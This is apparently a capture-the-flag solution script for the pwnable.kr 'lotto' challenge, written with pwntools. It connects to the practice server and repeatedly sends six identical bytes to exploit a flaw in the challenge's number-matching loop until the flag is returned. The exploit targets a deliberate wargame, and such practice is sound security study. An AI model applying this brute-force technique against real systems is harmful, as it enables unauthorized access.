import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()

PROG = './lotto'
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(PROG, 'lotto', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d)


### ------------------ EXPLOIT ------------------ ###

r = start()
flag = None

# Exploit is in the nested for loop - the chances to get a match are much higher
while True:
    r.ru(b'Exit\n')
    r.sl(b'1')
    r.sl(b'\x01' * 6)
    r.rl()
    flag = r.rl()
    if b'bad' not in flag:
        break

print(flag)

r.interactive()
